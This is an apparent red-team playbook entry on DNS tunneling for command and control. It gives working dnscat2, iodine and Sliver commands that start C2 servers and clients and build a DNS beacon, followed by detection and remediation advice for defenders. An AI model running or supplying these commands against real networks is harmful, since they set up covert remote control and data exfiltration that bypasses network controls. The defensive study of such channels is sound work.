---
id: COMM-DNS-TUNNELING-C2-CHANNEL
title: "DNS Tunneling C2 Channel"
category: command-and-control
attack: ["T1071.004", "T1572", "T1132.001"]
platforms: ["windows", "linux", "network"]
tags: ["dns", "tunneling", "dnscat2", "iodine"]
tools: ["dnscat2", "iodine", "sliver"]
risk: medium
---
# DNS Tunneling C2 Channel

> **ATT&CK:** T1071.004, T1572, T1132.001 · **Category:** Command & Control · **Platforms:** windows, linux, network · **OPSEC risk:** medium

## Overview

DNS C2 smuggles command-and-control data inside DNS queries and responses, encoding tasks/output into subdomain labels and record data (TXT, NULL, CNAME, A). It is valuable as a fallback channel in restrictive environments because internal hosts are almost always allowed to resolve DNS and recursive resolvers forward queries outbound for you. Setup requires delegating a subdomain to your C2 host via an NS record so your authoritative server receives the tunneled queries; the trade-off is low bandwidth and high query volume.

## Commands

```bash
# dnscat2: run the authoritative server (the Ruby `dnscat2.rb`) for your delegated <DOMAIN> with a pre-shared secret.
ruby dnscat2.rb --dns "domain=<DOMAIN>,host=0.0.0.0" --secret=<SECRET>
# dnscat2 client: the compiled C client binary is named `dnscat` (not `dnscat2`); this tunnels through the real DNS hierarchy to the delegated domain.
./dnscat --secret=<SECRET> <DOMAIN>
# dnscat2 client (`dnscat`): direct-to-server mode (no delegation) for lab/CTF testing.
./dnscat --dns server=<LHOST>,port=53 --secret=<SECRET>
# iodine: start the IP-over-DNS server, assigning the tunnel subnet to the delegated <DOMAIN>.
iodined -f -c -P <SECRET> 10.0.0.1 <DOMAIN>
# iodine client: bring up the TUN interface and route IP traffic over DNS.
iodine -f -P <SECRET> <DOMAIN>
# Sliver: start a DNS listener and build a DNS beacon (note the trailing dot).
dns --domains <DOMAIN>.
generate beacon --dns <DOMAIN>. --os windows --save /tmp/
```

## Detection & OPSEC

DNS tunneling is loud to anyone logging DNS. Indicators include a high volume of queries to a single domain, long and high-entropy subdomain labels, unusual record types (TXT, NULL, CNAME) in bulk, abnormally large responses, and a sustained query rate from one host. Zeek dns.log, Windows DNS Analytical logs, and resolver logs (BIND query logs, Microsoft DNS) surface these patterns, and entropy/volume analytics (RITA, Suricata DNS rules, NDR) score them. Because queries often egress via the internal resolver, host-to-domain mapping requires correlating client-to-resolver and resolver-to-internet logs. A high ratio of unique subdomains to a single parent domain, and queries that never resolve to cacheable A records, are strong tells.

## Remediation

Allow only internal resolvers to send DNS outbound and block direct outbound 53 (and DoH/DoT to unauthorized providers) from endpoints. Log and inspect all DNS at the resolver; deploy analytics that alert on per-domain query volume, label length/entropy, and bulk TXT/NULL usage. Sinkhole or block tunneling domains via DNS Response Policy Zones (RPZ) and feed known tunneling/newly-registered domains from threat intel. Rate-limit queries per client, cap response sizes where feasible, and enable Windows DNS Analytical logging / Zeek dns.log for hunting. Treat sustained high-entropy traffic to a single newly-seen domain as an incident and correlate the originating host via resolver query logs.

## References

- https://attack.mitre.org/techniques/T1071/004/
- https://github.com/iagox86/dnscat2
- https://github.com/yarrick/iodine

